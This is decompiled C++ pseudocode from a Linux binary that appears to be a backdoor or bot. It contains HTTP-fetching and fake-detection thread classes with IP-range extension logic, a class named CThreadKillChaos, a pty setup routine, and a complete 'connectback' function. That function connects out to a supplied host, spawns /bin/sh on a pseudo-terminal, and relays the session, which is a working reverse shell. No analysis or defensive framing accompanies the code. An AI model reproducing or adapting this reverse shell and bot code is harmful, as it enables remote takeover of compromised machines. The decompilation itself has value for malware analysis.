  *(undefined ***)this = &PTR__CThreadFXConnection_081054e8;
                    /* try { // try from 08083c9d to 08083ca1 has its CatchHandler @ 08083ca7 */
  std::string::~string((string *)(this + 0x38));
  CThread::~CThread((CThread *)this);
  return;
}

// ---- ~CThreadFXConnection @ 08083d00 ----
/* CThreadFXConnection::~CThreadFXConnection() */

void __thiscall CThreadFXConnection::~CThreadFXConnection(CThreadFXConnection *this)

{
  *(undefined ***)this = &PTR__CThreadFXConnection_081054e8;
                    /* try { // try from 08083d1b to 08083d1f has its CatchHandler @ 08083d25 */
  std::string::~string((string *)(this + 0x38));
  CThread::~CThread((CThread *)this);
  return;
}

// ---- ~CThreadFXConnection @ 08083d7e ----

/* CThreadFXConnection::~CThreadFXConnection() */

void __thiscall CThreadFXConnection::~CThreadFXConnection(CThreadFXConnection *this)

{
  *(undefined ***)this = &PTR__CThreadFXConnection_081054e8;
                    /* try { // try from 08083d99 to 08083d9d has its CatchHandler @ 08083da3 */
  std::string::~string((string *)(this + 0x38));
  CThread::~CThread((CThread *)this);
  operator_delete(this);
  return;
}

// ---- CloseSocket @ 08083e66 ----

/* CThreadFXConnection::CloseSocket() */

void __thiscall CThreadFXConnection::CloseSocket(CThreadFXConnection *this)

{
  CNetBase::Close(*(int *)(this + 0x3c));
  return;
}

// ---- IpExtend @ 08084538 ----

/* CThreadFakeDetect::IpExtend(unsigned int, unsigned int, bool) */

uint __thiscall
CThreadFakeDetect::IpExtend(CThreadFakeDetect *this,uint param_1,uint param_2,bool param_3)

{
  uint uVar1;
  in_addr_t iVar2;
  int iVar3;
  uint local_1c;
  uint local_c;
  int local_8;
  
  local_8 = CUtility::IpDistance(param_1,param_2);
  if (local_8 == 0) {
    local_8 = 0x1000;
  }
  if (param_3) {
    local_c = CUtility::IpMinus(param_1,local_8);
  }
  else {
    local_c = CUtility::IpPlus(param_2,local_8);
  }
  uVar1 = CUtility::IpSkipLan(local_c,param_3,false);
  local_1c = CUtility::IpSkipSpecIp(uVar1,param_3,false);
  iVar2 = inet_addr("1.0.0.0");
  iVar3 = CUtility::IpCompare(local_1c,iVar2);
  if (iVar3 < 1) {
    iVar2 = inet_addr("255.0.0.0");
    iVar3 = CUtility::IpCompare(local_1c,iVar2);
    if (iVar3 < 0) {
      local_1c = inet_addr("254.255.255.254");
    }
  }
  else {
    local_1c = inet_addr("1.0.0.1");
  }
  return local_1c;
}

// ---- CThreadHttpGet @ 08084b34 ----

/* CThreadHttpGet::CThreadHttpGet() */

void __thiscall CThreadHttpGet::CThreadHttpGet(CThreadHttpGet *this)

{
  CThread::CThread((CThread *)this);
  *(undefined ***)this = &PTR__CThreadHttpGet_081055e8;
                    /* try { // try from 08084b63 to 08084b67 has its CatchHandler @ 08084ceb */
  CMiniStream::CMiniStream((CMiniStream *)(this + 0x34),0x400);
                    /* try { // try from 08084b7a to 08084b7e has its CatchHandler @ 08084cce */
  CMiniStream::CMiniStream((CMiniStream *)(this + 0x4c),0x400);
                    /* try { // try from 08084b8c to 08084b90 has its CatchHandler @ 08084cb1 */
  CMiniHttpReq::CMiniHttpReq((CMiniHttpReq *)(this + 100));
                    /* try { // try from 08084ba0 to 08084ba4 has its CatchHandler @ 08084c94 */
  CMiniHttpRes::CMiniHttpRes((CMiniHttpRes *)(this + 0x84));
  *(undefined4 *)(this + 0xa4) = 0;
                    /* try { // try from 08084bc1 to 08084bc5 has its CatchHandler @ 08084c75 */
  std::string::string((string *)(this + 0xa8));
                    /* try { // try from 08084bd5 to 08084bd9 has its CatchHandler @ 08084c56 */
  CMiniUrl::CMiniUrl((CMiniUrl *)(this + 0xac));
  this[0xd4] = (CThreadHttpGet)0x0;
                    /* try { // try from 08084bf3 to 08084bf7 has its CatchHandler @ 08084c37 */
  CThreadCondition::CThreadCondition((CThreadCondition *)(this + 0xd8));
                    /* try { // try from 08084c0b to 08084c0f has its CatchHandler @ 08084c18 */
  CThreadCondition::InitCondition((int)(this + 0xd8),(char *)0x0);
  return;
}

// ---- CThreadHttpGet @ 08084d14 ----

/* CThreadHttpGet::CThreadHttpGet() */

void __thiscall CThreadHttpGet::CThreadHttpGet(CThreadHttpGet *this)

{
  CThread::CThread((CThread *)this);
  *(undefined ***)this = &PTR__CThreadHttpGet_081055e8;
                    /* try { // try from 08084d43 to 08084d47 has its CatchHandler @ 08084ecb */
  CMiniStream::CMiniStream((CMiniStream *)(this + 0x34),0x400);
                    /* try { // try from 08084d5a to 08084d5e has its CatchHandler @ 08084eae */
  CMiniStream::CMiniStream((CMiniStream *)(this + 0x4c),0x400);
                    /* try { // try from 08084d6c to 08084d70 has its CatchHandler @ 08084e91 */
  CMiniHttpReq::CMiniHttpReq((CMiniHttpReq *)(this + 100));
                    /* try { // try from 08084d80 to 08084d84 has its CatchHandler @ 08084e74 */
  CMiniHttpRes::CMiniHttpRes((CMiniHttpRes *)(this + 0x84));
  *(undefined4 *)(this + 0xa4) = 0;
                    /* try { // try from 08084da1 to 08084da5 has its CatchHandler @ 08084e55 */
  std::string::string((string *)(this + 0xa8));
                    /* try { // try from 08084db5 to 08084db9 has its CatchHandler @ 08084e36 */
  CMiniUrl::CMiniUrl((CMiniUrl *)(this + 0xac));
  this[0xd4] = (CThreadHttpGet)0x0;
                    /* try { // try from 08084dd3 to 08084dd7 has its CatchHandler @ 08084e17 */
  CThreadCondition::CThreadCondition((CThreadCondition *)(this + 0xd8));
                    /* try { // try from 08084deb to 08084def has its CatchHandler @ 08084df8 */
  CThreadCondition::InitCondition((int)(this + 0xd8),(char *)0x0);
  return;
}

// ---- ~CThreadHttpGet @ 08084ef4 ----
/* CThreadHttpGet::~CThreadHttpGet() */

void __thiscall CThreadHttpGet::~CThreadHttpGet(CThreadHttpGet *this)

{
  *(undefined ***)this = &PTR__CThreadHttpGet_081055e8;
  if (*(int *)(this + 0xcc) != 0) {
    if (*(int *)(this + 0xcc) != 0) {
      operator_delete__(*(void **)(this + 0xcc));
    }
    *(undefined4 *)(this + 0xcc) = 0;
  }
                    /* try { // try from 08084f4d to 08084f51 has its CatchHandler @ 08084f57 */
  CThreadCondition::DestroyCondition((CThreadCondition *)(this + 0xd8));
                    /* try { // try from 08084f8c to 08084f90 has its CatchHandler @ 08084f96 */
  CThreadCondition::~CThreadCondition((CThreadCondition *)(this + 0xd8));
                    /* try { // try from 08084fcb to 08084fcf has its CatchHandler @ 08084fd5 */
  CMiniUrl::~CMiniUrl((CMiniUrl *)(this + 0xac));
                    /* try { // try from 0808500a to 0808500e has its CatchHandler @ 08085014 */
  std::string::~string((string *)(this + 0xa8));
                    /* try { // try from 08085049 to 0808504d has its CatchHandler @ 08085053 */
  CMiniHttpRes::~CMiniHttpRes((CMiniHttpRes *)(this + 0x84));
                    /* try { // try from 08085084 to 08085088 has its CatchHandler @ 0808508e */
  CMiniHttpReq::~CMiniHttpReq((CMiniHttpReq *)(this + 100));
                    /* try { // try from 080850bf to 080850c3 has its CatchHandler @ 080850c9 */
  CMiniStream::~CMiniStream((CMiniStream *)(this + 0x4c));
                    /* try { // try from 080850fa to 080850fe has its CatchHandler @ 08085104 */
  CMiniStream::~CMiniStream((CMiniStream *)(this + 0x34));
  CThread::~CThread((CThread *)this);
  return;
}

// ---- ~CThreadHttpGet @ 0808515c ----
/* CThreadHttpGet::~CThreadHttpGet() */

void __thiscall CThreadHttpGet::~CThreadHttpGet(CThreadHttpGet *this)

{
  *(undefined ***)this = &PTR__CThreadHttpGet_081055e8;
  if (*(int *)(this + 0xcc) != 0) {
    if (*(int *)(this + 0xcc) != 0) {
      operator_delete__(*(void **)(this + 0xcc));
    }
    *(undefined4 *)(this + 0xcc) = 0;
  }
                    /* try { // try from 080851b5 to 080851b9 has its CatchHandler @ 080851bf */
  CThreadCondition::DestroyCondition((CThreadCondition *)(this + 0xd8));
                    /* try { // try from 080851f4 to 080851f8 has its CatchHandler @ 080851fe */
  CThreadCondition::~CThreadCondition((CThreadCondition *)(this + 0xd8));
                    /* try { // try from 08085233 to 08085237 has its CatchHandler @ 0808523d */
  CMiniUrl::~CMiniUrl((CMiniUrl *)(this + 0xac));
                    /* try { // try from 08085272 to 08085276 has its CatchHandler @ 0808527c */
  std::string::~string((string *)(this + 0xa8));
                    /* try { // try from 080852b1 to 080852b5 has its CatchHandler @ 080852bb */
  CMiniHttpRes::~CMiniHttpRes((CMiniHttpRes *)(this + 0x84));
                    /* try { // try from 080852ec to 080852f0 has its CatchHandler @ 080852f6 */
  CMiniHttpReq::~CMiniHttpReq((CMiniHttpReq *)(this + 100));
                    /* try { // try from 08085327 to 0808532b has its CatchHandler @ 08085331 */
  CMiniStream::~CMiniStream((CMiniStream *)(this + 0x4c));
                    /* try { // try from 08085362 to 08085366 has its CatchHandler @ 0808536c */
  CMiniStream::~CMiniStream((CMiniStream *)(this + 0x34));
  CThread::~CThread((CThread *)this);
  return;
}

// ---- ~CThreadHttpGet @ 080853c4 ----

/* CThreadHttpGet::~CThreadHttpGet() */

void __thiscall CThreadHttpGet::~CThreadHttpGet(CThreadHttpGet *this)

{
  *(undefined ***)this = &PTR__CThreadHttpGet_081055e8;
  if (*(int *)(this + 0xcc) != 0) {
    if (*(int *)(this + 0xcc) != 0) {
      operator_delete__(*(void **)(this + 0xcc));
    }
    *(undefined4 *)(this + 0xcc) = 0;
  }
                    /* try { // try from 0808541d to 08085421 has its CatchHandler @ 08085427 */
  CThreadCondition::DestroyCondition((CThreadCondition *)(this + 0xd8));
                    /* try { // try from 0808545c to 08085460 has its CatchHandler @ 08085466 */
  CThreadCondition::~CThreadCondition((CThreadCondition *)(this + 0xd8));
                    /* try { // try from 0808549b to 0808549f has its CatchHandler @ 080854a5 */
  CMiniUrl::~CMiniUrl((CMiniUrl *)(this + 0xac));
                    /* try { // try from 080854da to 080854de has its CatchHandler @ 080854e4 */
  std::string::~string((string *)(this + 0xa8));
                    /* try { // try from 08085519 to 0808551d has its CatchHandler @ 08085523 */
  CMiniHttpRes::~CMiniHttpRes((CMiniHttpRes *)(this + 0x84));
                    /* try { // try from 08085554 to 08085558 has its CatchHandler @ 0808555e */
  CMiniHttpReq::~CMiniHttpReq((CMiniHttpReq *)(this + 100));
                    /* try { // try from 0808558f to 08085593 has its CatchHandler @ 08085599 */
  CMiniStream::~CMiniStream((CMiniStream *)(this + 0x4c));
                    /* try { // try from 080855ca to 080855ce has its CatchHandler @ 080855d4 */
  CMiniStream::~CMiniStream((CMiniStream *)(this + 0x34));
  CThread::~CThread((CThread *)this);
  operator_delete(this);
  return;
}

// ---- CloseSocket @ 0808566c ----

/* CThreadHttpGet::CloseSocket() */

undefined4 __thiscall CThreadHttpGet::CloseSocket(CThreadHttpGet *this)

{
  if (0 < *(int *)(this + 0xa4)) {
    CNetBase::Close(*(int *)(this + 0xa4));
    *(undefined4 *)(this + 0xa4) = 0;
  }
  return 0;
}

// ---- Connect @ 080856a8 ----

/* CThreadHttpGet::Connect() */

undefined4 __thiscall CThreadHttpGet::Connect(CThreadHttpGet *this)

{
  char cVar1;
  ushort uVar2;
  undefined4 uVar3;
  byte *pbVar4;
  char *pcVar5;
  int iVar6;
  byte *pbVar7;
  bool bVar8;
  bool bVar9;
  undefined4 local_28;
  int local_20;
  string local_1c [4];
  string local_18 [4];
  int local_14;
  
  CMiniUrl::GetHostName();
                    /* try { // try from 080856d0 to 080856e9 has its CatchHandler @ 080856ef */
  std::string::c_str(local_18);
  CDNSCache::GetIpFromDomain((char *)local_1c);
  std::string::~string(local_18);
                    /* try { // try from 08085728 to 08085856 has its CatchHandler @ 08085863 */
  cVar1 = std::string::empty(local_1c);
  if (cVar1 == '\0') {
    local_20 = 0;
    uVar3 = CNetBase::CreateSocket(6);
    *(undefined4 *)(this + 0xa4) = uVar3;
    if (*(int *)(this + 0xa4) < 1) {
      local_28 = 0xffffffff;
    }
    else {
      pbVar4 = (byte *)std::string::c_str(local_1c);
      bVar8 = (undefined1 *)0xffffffef < &stack0xffffffb4;
      bVar9 = &stack0x00000000 == (undefined1 *)0x3c;
      iVar6 = 10;
      pbVar7 = &DAT_08105606;
      do {
        if (iVar6 == 0) break;
        iVar6 = iVar6 + -1;
        bVar8 = *pbVar7 < *pbVar4;
        bVar9 = *pbVar7 == *pbVar4;
        pbVar7 = pbVar7 + 1;
        pbVar4 = pbVar4 + 1;
      } while (bVar9);
      if ((!bVar8 && !bVar9) == bVar8) {
        CloseSocket(this);
        local_28 = 0xffffffff;
      }
      else {
        uVar2 = CMiniUrl::GetPortNumber((CMiniUrl *)(this + 0xac));
        pcVar5 = (char *)std::string::c_str(local_1c);
        local_14 = CNetBase::Connect(&local_20,*(int *)(this + 0xa4),pcVar5,uVar2,10000);
        if (local_14 == 0) {
          CNetBase::SetBlock(*(int *)(this + 0xa4),true);
          local_28 = 0;
        }
        else {
          CloseSocket(this);
          local_28 = 0xffffffff;
        }
      }
    }
  }
  else {
    local_28 = 0xffffffff;
  }
  std::string::~string(local_1c);
  return local_28;
}

// ---- ParseHeader @ 08085e9c ----
/* CThreadHttpGet::ParseHeader() */

undefined4 __thiscall CThreadHttpGet::ParseHeader(CThreadHttpGet *this)

{
  bool bVar1;
  char cVar2;
  int iVar3;
  char *pcVar4;
  undefined4 local_78;
  string local_5c [7];
  allocator<char> local_55;
  string local_54 [7];
  allocator<char> local_4d;
  string local_4c [4];
  string local_48 [7];
  allocator<char> local_41;
  string local_40 [4];
  string local_3c [7];
  allocator<char> local_35;
  string local_34 [4];
  string local_30 [4];
  string local_2c [4];
  string local_28 [4];
  string local_24 [4];
  string local_20 [4];
  string local_1c [7];
  allocator<char> local_15;
  undefined4 local_14;
  int local_10;
  char *local_c;
  
  local_14 = 0xffffffff;
  local_10 = CNetBase::Recv(*(int *)(this + 0xa4),*(void **)(this + 0xcc),*(uint *)(this + 0xd0));
  if (local_10 < 1) {
    local_78 = local_14;
  }
  else {
    local_c = strstr(*(char **)(this + 0xcc),"\r\n\r\n");
    if (local_c == (char *)0x0) {
      *(undefined1 *)(*(int *)(this + 0xcc) + local_10 + 1) = 0;
      local_78 = local_14;
    }
    else {
      std::allocator<char>::allocator();
                    /* try { // try from 08085f60 to 08085f64 has its CatchHandler @ 08085f6a */
      std::string::string(local_5c,*(char **)(this + 0xcc),(int)local_c - *(int *)(this + 0xcc),
                          &local_55);
      std::allocator<char>::~allocator(&local_55);
                    /* try { // try from 08085fc2 to 08085fc6 has its CatchHandler @ 08086579 */
      iVar3 = CMiniHttpRes::ParseHeader
                        ((CMiniHttpRes *)(this + 0x84),*(char **)(this + 0xcc),
                         (int)local_c - *(int *)(this + 0xcc));
      if (iVar3 == 0) {
        local_c = local_c + 4;
        std::allocator<char>::allocator();
                    /* try { // try from 0808600b to 0808602c has its CatchHandler @ 0808606a */
        std::string::string(local_54,"CONTENT-LOCATION",&local_4d);
        cVar2 = CMiniHttpRes::HasField(this + 0x84,local_54);
        if ((cVar2 == '\x01') &&
           (iVar3 = CMiniHttpRes::GetCode((CMiniHttpRes *)(this + 0x84)), iVar3 == 0x12e)) {
          bVar1 = true;
        }
        else {
          bVar1 = false;
        }
                    /* try { // try from 08086097 to 0808609b has its CatchHandler @ 080860a1 */
        std::string::~string(local_54);
        std::allocator<char>::~allocator(&local_4d);
        if (bVar1) {
                    /* try { // try from 080860f5 to 080860f9 has its CatchHandler @ 08086579 */
          CMiniUrl::Clear((CMiniUrl *)(this + 0xac));
          std::allocator<char>::allocator();
                    /* try { // try from 0808611c to 08086120 has its CatchHandler @ 080861bd */
          std::string::string(local_48,"CONTENT-LOCATION",&local_41);
                    /* try { // try from 08086138 to 0808613c has its CatchHandler @ 08086192 */
          CMiniHttpRes::GetField(local_4c,this + 0x84,local_48);
                    /* try { // try from 08086147 to 08086161 has its CatchHandler @ 08086167 */
          pcVar4 = (char *)std::string::c_str(local_4c);
          CMiniUrl::CrackUrl((CMiniUrl *)(this + 0xac),pcVar4);
                    /* try { // try from 08086188 to 0808618c has its CatchHandler @ 08086192 */
          std::string::~string(local_4c);
                    /* try { // try from 080861b3 to 080861b7 has its CatchHandler @ 080861bd */
          std::string::~string(local_48);
          std::allocator<char>::~allocator(&local_41);
                    /* try { // try from 080861f9 to 080861fd has its CatchHandler @ 08086579 */
          CMiniUrl::GetHostName();
          std::allocator<char>::allocator();
                    /* try { // try from 08086220 to 08086224 has its CatchHandler @ 0808626f */
          std::string::string(local_3c,"Host",&local_35);
                    /* try { // try from 0808623a to 0808623e has its CatchHandler @ 08086244 */
          CMiniHttpReq::SetField((CMiniHttpReq *)(this + 100),local_3c,local_40);
                    /* try { // try from 08086265 to 08086269 has its CatchHandler @ 0808626f */
          std::string::~string(local_3c);
          std::allocator<char>::~allocator(&local_35);
                    /* try { // try from 0808629f to 080862a3 has its CatchHandler @ 08086579 */
          std::string::~string(local_40);
                    /* try { // try from 080862d3 to 080862d7 has its CatchHandler @ 08086579 */
          CMiniUrl::GetExtraInfo();
                    /* try { // try from 080862eb to 080862ef has its CatchHandler @ 080863fe */
          CMiniUrl::GetUrlPath();
                    /* try { // try from 08086303 to 08086307 has its CatchHandler @ 080863d3 */
          std::operator+((char *)local_28,(string *)&DAT_0810562e);
                    /* try { // try from 0808631a to 0808631e has its CatchHandler @ 080863a8 */
          std::operator+(local_30,local_28);
          pcVar4 = " HTTP/1.1";
                    /* try { // try from 08086332 to 08086336 has its CatchHandler @ 0808637d */
          std::operator+(local_34,(char *)local_30);
                    /* try { // try from 08086348 to 0808634c has its CatchHandler @ 08086352 */
          CMiniHttpReq::SetCmd((CMiniHttpReq *)(this + 100),local_34,pcVar4);
                    /* try { // try from 08086373 to 08086377 has its CatchHandler @ 0808637d */
          std::string::~string(local_34);
                    /* try { // try from 0808639e to 080863a2 has its CatchHandler @ 080863a8 */
          std::string::~string(local_30);
                    /* try { // try from 080863c9 to 080863cd has its CatchHandler @ 080863d3 */
          std::string::~string(local_28);
                    /* try { // try from 080863f4 to 080863f8 has its CatchHandler @ 080863fe */
          std::string::~string(local_24);
                    /* try { // try from 08086422 to 0808643e has its CatchHandler @ 08086579 */
          std::string::~string(local_2c);
          std::string::string(local_20,(string *)(this + 0xa8));
          std::allocator<char>::allocator();
                    /* try { // try from 08086461 to 08086465 has its CatchHandler @ 080864b0 */
          std::string::string(local_1c,"Referer",&local_15);
                    /* try { // try from 0808647b to 0808647f has its CatchHandler @ 08086485 */
          CMiniHttpReq::SetField((CMiniHttpReq *)(this + 100),local_1c,local_20);
                    /* try { // try from 080864a6 to 080864aa has its CatchHandler @ 080864b0 */
          std::string::~string(local_1c);
          std::allocator<char>::~allocator(&local_15);
                    /* try { // try from 080864e0 to 080864e4 has its CatchHandler @ 08086579 */
          std::string::~string(local_20);
          local_78 = local_14;
        }
        else {
          iVar3 = CMiniHttpRes::GetCode((CMiniHttpRes *)(this + 0x84));
          if (iVar3 == 200) {
                    /* try { // try from 0808654d to 08086551 has its CatchHandler @ 08086579 */
            CMiniStream::Write((CMiniStream *)(this + 0x34),local_c,
                               local_10 - ((int)local_c - *(int *)(this + 0xcc)));
            local_78 = 0;
          }
          else {
            *(undefined1 *)(*(int *)(this + 0xcc) + local_10 + 1) = 0;
            local_78 = local_14;
          }
        }
      }
      else {
        local_78 = local_14;
      }
      std::string::~string(local_5c);
    }
  }
  return local_78;
}

// ---- SetUrl @ 08086916 ----

/* CThreadHttpGet::SetUrl(std::string, std::string) */

undefined4 __thiscall CThreadHttpGet::SetUrl(CThreadHttpGet *this,string *param_2,string *param_3)

{
  char cVar1;
  char *pcVar2;
  uint uVar3;
  undefined4 local_3c;
  string local_34 [4];
  string local_30 [7];
  allocator<char> local_29;
  string local_28 [4];
  string local_24 [4];
  string local_20 [4];
  string local_1c [4];
  string local_18 [4];
  string local_14 [4];
  string local_10 [7];
  allocator<char> local_9;
  
  std::string::operator=((string *)(this + 0xa8),param_2);
  CMiniUrl::Clear((CMiniUrl *)(this + 0xac));
  pcVar2 = (char *)std::string::c_str(param_2);
  cVar1 = CMiniUrl::CrackUrl((CMiniUrl *)(this + 0xac),pcVar2);
  if (cVar1 == '\0') {
    local_3c = 0xffffffff;
  }
  else {
    CMiniUrl::GetHostName();
    std::allocator<char>::allocator();
                    /* try { // try from 080869ab to 080869af has its CatchHandler @ 080869fa */
    std::string::string(local_30,"Host",&local_29);
                    /* try { // try from 080869c5 to 080869c9 has its CatchHandler @ 080869cf */
    CMiniHttpReq::SetField((CMiniHttpReq *)(this + 100),local_30,local_34);
                    /* try { // try from 080869f0 to 080869f4 has its CatchHandler @ 080869fa */
    std::string::~string(local_30);
    std::allocator<char>::~allocator(&local_29);
    std::string::~string(local_34);
    CMiniUrl::GetExtraInfo();
                    /* try { // try from 08086a5a to 08086a5e has its CatchHandler @ 08086b8f */
    CMiniUrl::GetUrlPath();
                    /* try { // try from 08086a94 to 08086a98 has its CatchHandler @ 08086b64 */
    std::operator+((char *)local_1c,(string *)&DAT_0810562e);
                    /* try { // try from 08086aab to 08086aaf has its CatchHandler @ 08086b39 */
    std::operator+(local_24,local_1c);
    pcVar2 = " HTTP/1.1";
                    /* try { // try from 08086ac3 to 08086ac7 has its CatchHandler @ 08086b0e */
    std::operator+(local_28,(char *)local_24);
                    /* try { // try from 08086ad9 to 08086add has its CatchHandler @ 08086ae3 */
    CMiniHttpReq::SetCmd((CMiniHttpReq *)(this + 100),local_28,pcVar2);
                    /* try { // try from 08086b04 to 08086b08 has its CatchHandler @ 08086b0e */
    std::string::~string(local_28);
                    /* try { // try from 08086b2f to 08086b33 has its CatchHandler @ 08086b39 */
    std::string::~string(local_24);
                    /* try { // try from 08086b5a to 08086b5e has its CatchHandler @ 08086b64 */
    std::string::~string(local_1c);
                    /* try { // try from 08086b85 to 08086b89 has its CatchHandler @ 08086b8f */
    std::string::~string(local_18);
    std::string::~string(local_20);
    uVar3 = std::string::length(param_3);
    if (7 < uVar3) {
      std::string::string(local_14,param_3);
      std::allocator<char>::allocator();
                    /* try { // try from 08086c0e to 08086c12 has its CatchHandler @ 08086c5d */
      std::string::string(local_10,"Referer",&local_9);
                    /* try { // try from 08086c28 to 08086c2c has its CatchHandler @ 08086c32 */
      CMiniHttpReq::SetField((CMiniHttpReq *)(this + 100),local_10,local_14);
                    /* try { // try from 08086c53 to 08086c57 has its CatchHandler @ 08086c5d */
      std::string::~string(local_10);
      std::allocator<char>::~allocator(&local_9);
      std::string::~string(local_14);
    }
    local_3c = 0;
  }
  return local_3c;
}

// ---- CThreadKillChaos @ 08086e40 ----

/* CThreadKillChaos::CThreadKillChaos() */

void __thiscall CThreadKillChaos::CThreadKillChaos(CThreadKillChaos *this)

{
  CThread::CThread((CThread *)this);
  *(undefined ***)this = &PTR__CThreadKillChaos_08105690;
  return;
}

// ---- CThreadKillChaos @ 08086e62 ----

/* CThreadKillChaos::CThreadKillChaos() */

void __thiscall CThreadKillChaos::CThreadKillChaos(CThreadKillChaos *this)

{
  CThread::CThread((CThread *)this);
  *(undefined ***)this = &PTR__CThreadKillChaos_08105690;
  return;
}

// ---- ~CThreadKillChaos @ 08086e84 ----
/* CThreadKillChaos::~CThreadKillChaos() */

void __thiscall CThreadKillChaos::~CThreadKillChaos(CThreadKillChaos *this)

{
  *(undefined ***)this = &PTR__CThreadKillChaos_08105690;
  CThread::~CThread((CThread *)this);
  return;
}

// ---- ~CThreadKillChaos @ 08086ebc ----
/* CThreadKillChaos::~CThreadKillChaos() */

void __thiscall CThreadKillChaos::~CThreadKillChaos(CThreadKillChaos *this)

{
  *(undefined ***)this = &PTR__CThreadKillChaos_08105690;
  CThread::~CThread((CThread *)this);
  return;
}

// ---- ~CThreadKillChaos @ 08086ef4 ----

/* CThreadKillChaos::~CThreadKillChaos() */

void __thiscall CThreadKillChaos::~CThreadKillChaos(CThreadKillChaos *this)

{
  *(undefined ***)this = &PTR__CThreadKillChaos_08105690;
  CThread::~CThread((CThread *)this);
  operator_delete(this);
  return;
}

// ---- ptym_open @ 08087b02 ----

/* ptym_open(char*) */

int __regparm3 ptym_open(char *param_1)

{
  char *pcVar1;
  int iVar2;
  char *pcVar3;
  int local_24;
  
  pcVar1 = "/dev/ptmx";
  pcVar3 = param_1;
  for (iVar2 = 10; iVar2 != 0; iVar2 = iVar2 + -1) {
    *pcVar3 = *pcVar1;
    pcVar1 = pcVar1 + 1;
    pcVar3 = pcVar3 + 1;
  }
  local_24 = open(param_1,2);
  if (local_24 < 0) {
    local_24 = -1;
  }
  else {
    iVar2 = grantpt(local_24);
    if (iVar2 < 0) {
      close(local_24);
      local_24 = -1;
    }
    else {
      iVar2 = unlockpt(local_24);
      if (iVar2 < 0) {
        close(local_24);
        local_24 = -1;
      }
      else {
        pcVar1 = ptsname(local_24);
        if (pcVar1 == (char *)0x0) {
          close(local_24);
          local_24 = -1;
        }
        else {
          strcpy(param_1,pcVar1);
        }
      }
    }
  }
  return local_24;
}

// ---- connectback @ 08087dde ----

/* connectback(char const*, unsigned short) */

void connectback(char *param_1,ushort param_2)

{
  byte *pbVar1;
  int iVar2;
  uint uVar3;
  undefined1 *puVar4;
  __fd_mask *p_Var5;
  undefined1 *puVar6;
  undefined4 local_85e4;
  ushort local_85e0;
  undefined1 local_85dc [32768];
  char *local_5dc;
  undefined4 local_5d8;
  char local_1dc [256];
  fd_set local_dc;
  short local_5a;
  short local_58;
  undefined2 local_56;
  undefined4 local_54;
  byte local_50;
  byte local_4f;
  byte local_4e;
  byte local_4d;
  int local_4c;
  uint local_48;
  char *local_44;
  undefined *puStack_40;
  undefined4 uStack_3c;
  int local_38;
  uint local_34;
  int local_30;
  __pid_t local_2c;
  int local_28;
  __fd_mask *local_24;
  uint local_20;
  uint local_1c;
  undefined1 *local_18;
  undefined1 *local_14;
  uint local_10;
  
  local_85e0 = param_2;
  CUtility::Sleep(1000);
  local_34 = CNetBase::CreateSocket(6);
  if (-1 < (int)local_34) {
    local_30 = CNetBase::Connect(&local_38,local_34,param_1,local_85e0,60000);
    if (local_30 < 0) {
      CNetBase::Close(local_34);
    }
    else {
      local_44 = connectback(char_const*,unsigned_short)::C_128;
      puStack_40 = PTR_DAT_081057d0;
      uStack_3c = DAT_081057d4;
      local_5dc = local_1dc;
      builtin_strncpy(local_1dc,"/root",6);
      local_5d8 = 0;
      local_48 = 0;
      local_4c = 0;
      iVar2 = open_tty((int *)&local_48,&local_4c);
      if (iVar2 == 0) {
        CNetBase::Close(local_34);
      }
      else {
        setsid();
        local_2c = fork();
        if (local_2c == 0) {
          close(local_48);
          chdir("/root");
          setsid();
          ioctl(local_4c,0x540e);
          CNetBase::Close(local_34);
          signal(1,(__sighandler_t)0x0);
          signal(0x11,(__sighandler_t)0x0);
          dup2(local_4c,0);
          dup2(local_4c,1);
          dup2(local_4c,2);
          close(local_4c);
          execve("/bin/sh",&local_44,&local_5dc);
        }
        close(local_4c);
        signal(1,hangout);
        signal(0xf,hangout);
        do {
          while( true ) {
            do {
              iVar2 = 0x20;
              p_Var5 = local_dc.fds_bits;
              for (; iVar2 != 0; iVar2 = iVar2 + -1) {
                *p_Var5 = 0;
                p_Var5 = p_Var5 + 1;
              }
              local_28 = iVar2;
              local_24 = p_Var5;
              pbVar1 = (byte *)((int)local_dc.fds_bits +
                               ((int)(local_48 & 0x1f) >> 3) + (local_48 >> 5) * 4);
              *pbVar1 = *pbVar1 | '\x01' << (local_48 & 7);
              pbVar1 = (byte *)((int)local_dc.fds_bits +
                               ((int)(local_34 & 0x1f) >> 3) + (local_34 >> 5) * 4);
              *pbVar1 = *pbVar1 | '\x01' << (local_34 & 7);
              uVar3 = local_34;
              if ((int)local_34 < (int)local_48) {
                uVar3 = local_48;
              }
              local_85e4 = uVar3 + 1;
              iVar2 = select(local_85e4,&local_dc,(fd_set *)0x0,(fd_set *)0x0,(timeval *)0x0);
              if ((iVar2 < 0) ||
                 (((*(byte *)((int)local_dc.fds_bits +
                             ((int)(local_48 & 0x1f) >> 3) + (local_48 >> 5) * 4) >> (local_48 & 7)
                   & 1) != 0 &&
                  ((local_20 = r_read(local_48,local_85dc,0x8000), (int)local_20 < 1 ||
                   (iVar2 = r_write(local_34,local_85dc,local_20), iVar2 < 1))))))
              goto LAB_08088291;
            } while ((*(byte *)((int)local_dc.fds_bits +
                               ((int)(local_34 & 0x1f) >> 3) + (local_34 >> 5) * 4) >>
                      (local_34 & 7) & 1) == 0);
            local_14 = local_85dc;
            local_1c = r_read(local_34,local_85dc,0x8000);
            if ((int)local_1c < 1) goto LAB_08088291;
            local_18 = (undefined1 *)memchr(local_85dc,0x1d,local_1c);
            if (local_18 == (undefined1 *)0x0) break;
            local_10 = local_1c - ((int)local_18 - (int)local_85dc);
            if (5 < (int)local_10) {
              local_10 = 5;
            }
            puVar4 = local_18;
            puVar6 = (undefined1 *)((int)&local_54 + 3);
            for (uVar3 = local_10; uVar3 != 0; uVar3 = uVar3 + -1) {
              *puVar6 = *puVar4;
              puVar4 = puVar4 + 1;
              puVar6 = puVar6 + 1;
            }
            if ((int)local_10 < 5) {
              r_read(local_34,(void *)((int)&local_54 + local_10 + 3),5 - local_10);
            }
            local_54 = local_54 & 0xffff0000;
            local_56 = 0;
            local_58 = (ushort)local_50 * 0x100 + (ushort)local_4f;
            local_5a = (ushort)local_4e * 0x100 + (ushort)local_4d;
            ioctl(local_48,0x5414,&local_5a);
            kill(0,0x1c);
            r_write(local_48,local_85dc,(int)local_18 - (int)local_85dc);
            local_10 = (int)&local_85e4 + (local_1c - (int)local_18) + 3;
            if (0 < (int)local_10) {
              r_write(local_48,local_18 + 5,local_10);
            }
          }
          iVar2 = r_write(local_48,local_14,local_1c);
        } while (0 < iVar2);
LAB_08088291:
        close(local_48);
        waitpid(local_2c,(int *)0x0,0);
        vhangup();
        close(local_34);
      }
    }
  }
  return;
}

